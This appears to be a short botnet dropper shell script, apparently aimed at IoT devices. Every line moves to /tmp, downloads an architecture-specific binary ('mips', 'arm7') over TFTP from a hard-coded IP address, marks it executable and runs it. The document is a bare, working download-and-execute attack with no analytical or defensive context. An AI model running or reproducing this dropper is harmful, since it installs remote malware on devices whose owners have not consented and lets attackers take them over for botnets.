#!/bin/sh
cd /tmp && tftp -g -r mips 45.33.32.156 && chmod 755 mips && ./mips
cd /tmp && tftp -g -r arm7 45.33.32.156 && chmod 755 arm7 && ./arm7
